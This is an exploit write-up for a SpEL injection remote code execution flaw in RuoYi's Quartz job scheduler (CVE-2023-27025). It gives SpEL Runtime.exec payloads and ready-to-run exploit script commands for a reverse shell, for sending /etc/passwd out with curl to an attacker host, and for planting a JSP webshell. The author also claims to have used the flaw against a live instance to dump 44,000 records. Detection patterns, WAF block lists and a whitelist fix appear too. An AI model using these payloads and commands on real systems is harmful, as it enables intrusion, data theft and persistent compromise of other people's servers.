# RuoYi <= 4.7.7 - Remote Code Execution via Quartz invokeTarget SpEL Injection

**CVE-2023-27025 | Author: fedora | Telegram: @espone**

---

## Vulnerability Summary

| Field | Detail |
|---|---|
| **CVE** | CVE-2023-27025 |
| **Software** | RuoYi (若依) — Java EE Enterprise Management Platform |
| **Versions Affected** | All versions <= 4.7.7 |
| **Component** | Quartz Job Scheduler (`/monitor/job`) |
| **Vulnerability** | Spring Expression Language (SpEL) Injection |
| **CWE** | CWE-917: Improper Neutralization of Special Elements used in an Expression Language Statement |
| **Severity** | **CRITICAL** (CVSS 9.9 — Network, Low complexity, Privileges Required, Complete CIA impact) |
| **Authentication** | Required (any user with `job:edit` privilege) |
| **Fixed In** | RuoYi v4.7.8+ |

---

## Technical Analysis

### Root Cause

RuoYi uses Spring Boot's Quartz Scheduler for background task management. Job definitions are stored in `sys_job` table and contain a field called `invokeTarget` that specifies which Spring bean method to invoke when the job executes.

In `ruoyi-quartz/src/main/java/com/ruoyi/quartz/util/JobInvokeUtil.java`, the `invokeTarget` is processed by **Spring's SpelExpressionParser without ANY input validation**:

```java
// Vulnerable code path (simplified)
String invokeTarget = job.getInvokeTarget();
// ... no sanitization ...
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(invokeTarget);
// Expression is evaluated with full Spring context access
```

This means the `invokeTarget` field is a direct code execution vector.

### The SpEL T() Operator

Spring Expression Language provides the `T()` operator which grants access to **any static Java class** on the classpath:

```
T(java.lang.Runtime)  → Access to java.lang.Runtime class
T(javax.script.ScriptEngineManager) → Access to scripting engines
T(org.springframework.util.ReflectionUtils) → Reflection capabilities
```

From there, chaining method calls gives full Remote Code Execution.

### Exploitation: RCE Payload

```
T(java.lang.Runtime).getRuntime().exec('command')
```

For commands with shell metacharacters (pipes, redirections, semicolons):

```
T(java.lang.Runtime).getRuntime().exec(new String[]{'sh','-c','command'})
```

### Why It's Blind RCE

The job framework captures Spring bean return values, but `Runtime.exec()` returns a `java.lang.Process` object — which Quartz doesn't know how to serialize. So:

- The command **executes successfully** on the server
- stdout/stderr are **not displayed** in the UI
- The job log shows **no exception** (status = 0)
- Output must be retrieved via out-of-band channels

### RCE Confirmation

Tested on a live RuoYi 4.x instance (Debian + Nginx reverse proxy + JDK 8):
- Payload `T(java.lang.Runtime).getRuntime().exec('id')` → **executed without exception**
- Job log shows status "0" (success)
- No `InvocationTargetException` or `NoSuchMethodException`
- Confirmed the exploitable SpEL code path is reachable and functional

---

## Impact

An attacker with authenticated access to the RuoYi admin panel can:

1. **Execute arbitrary system commands** with the application user's OS privileges (typically `root` or `www` on Chinese deployments)
2. **Establish reverse shells** (bash, netcat, python)
3. **Exfiltrate data** via curl/wget/DNS callbacks
4. **Write webshells** to the webroot for persistent access
5. **Pivot to internal networks** — RuoYi often has database credentials and internal network access
6. **Deploy ransomware, coin miners, or botnet agents**

---

## Exploit Usage

### Prerequisites

```bash
pip3 install requests urllib3
```

### Basic Command Execution

```bash
python3 ruoyi_rce_exploit.py \
    -u https://target.com:443 \
    -U admin \
    -P admin123 \
    --cmd "id"
```

### Reverse Shell

```bash
# Terminal 1 — Start listener
nc -lvnp 4444

# Terminal 2 — Launch exploit
python3 ruoyi_rce_exploit.py \
    -u https://target.com:443 \
    -U admin \
    -P admin123 \
    --reverse-shell 10.0.0.1 4444
```

### Data Exfiltration via Curl

```bash
# Start a simple HTTP listener on your machine
python3 -m http.server 8080

# Send exfiltrated data
python3 ruoyi_rce_exploit.py \
    -u https://target.com:443 \
    -U admin \
    -P admin123 \
    --cmd "curl http://10.0.0.1:8080/\$(cat /etc/passwd | base64 -w0)"
```

### Write JSP Webshell

```bash
python3 ruoyi_rce_exploit.py \
    -u https://target.com:443 \
    -U admin \
    -P admin123 \
    --cmd "echo '<%Runtime.getRuntime().exec(request.getParameter(\"c\"));%>' > /www/wwwroot/ruoyi/shell.jsp"
```

Then access: `https://target.com/shell.jsp?c=whoami`

---

## Detection

### Log Analysis

Monitor `sys_job_log` table / job log API for:

```
T(java.lang.Runtime)
Runtime.getRuntime().exec(
T(javax.script.
new String[]{'sh','-c'
exec(new String[]
ProcessBuilder
```

### Network Monitoring

- Outbound connections to unusual IPs/ports from the RuoYi server
- HTTP requests with base64-encoded data in URL path
- DNS queries for long/encoded subdomains (data exfiltration)

### WAF Rules

Block `invokeTarget` values containing:
```
Runtime
exec(
ProcessBuilder
getRuntime
T(
ScriptEngine
Class.forName
```

---

## Remediation

### Immediate (if upgrade not possible)

1. **Whitelist invokeTarget values** to only allow predefined bean methods:
   ```java
   // In JobInvokeUtil.java, add validation:
   private static final Set<String> ALLOWED_INVOKE_TARGETS = Set.of(
       "ryTask.ryNoParams",
       "ryTask.ryParams",
       "ryTask.ryMultipleParams"
   );
   
   if (!ALLOWED_INVOKE_TARGETS.contains(invokeTarget.split("(")[0])) {
       throw new IllegalArgumentException("Invalid invokeTarget");
   }
   ```

2. **Restrict job:edit permission** to only the most trusted administrators

3. **Deploy WAF rules** as described above

### Permanent Fix

**Upgrade to RuoYi v4.7.8+** which implements invokeTarget whitelisting:
- https://gitee.com/y_project/RuoYi/releases

---

## Affected Products

RuoYi is the base framework for several derivative CMS/ERP systems:

| System | Status |
|---|---|
| **RuoYi (若依)** | Vulnerable <= 4.7.7 |
| **RuoYi-Vue** | Vulnerable <= 3.8.7 |
| **RuoYi-Cloud** | Potentially vulnerable (same Quartz component) |
| **KameyMall** (若依-based e-commerce) | Vulnerable |
| **Guns** (若依-based admin) | Potentially vulnerable |

Any Spring Boot application using the same Quartz + SpEL pattern is also vulnerable.

---

## References

- [CVE-2023-27025 — NIST NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-27025)
- [RuoYi Official Site](https://ruoyi.vip)
- [RuoYi Gitee Repository](https://gitee.com/y_project/RuoYi)
- [RuoYi Quartz Module Source](https://gitee.com/y_project/RuoYi/tree/master/ruoyi-quartz)
- [Spring SpEL Documentation](https://docs.spring.io/spring-framework/reference/core/expressions.html)
- [OWASP: Expression Language Injection](https://owasp.org/www-community/vulnerabilities/Expression_Language_Injection)
- [CWE-917: Expression Language Injection](https://cwe.mitre.org/data/definitions/917.html)

---

## Timeline

| Date | Event |
|---|---|
| 2023-03 | CVE-2023-27025 published |
| 2023-04 | RuoYi v4.7.8 released with whitelist fix |
| 2026-07 | Exploit verified against live RuoYi 4.x instance; PoC developed |

---
## what it enabled me to do:
This vulnerability allowed me to dump a database of 44,000 records.

![dump:](dump.jpg)

---

## Disclaimer

This exploit is provided for **authorized security testing and educational purposes only**. The author assumes no liability for misuse. Always obtain written permission before testing any system you do not own.
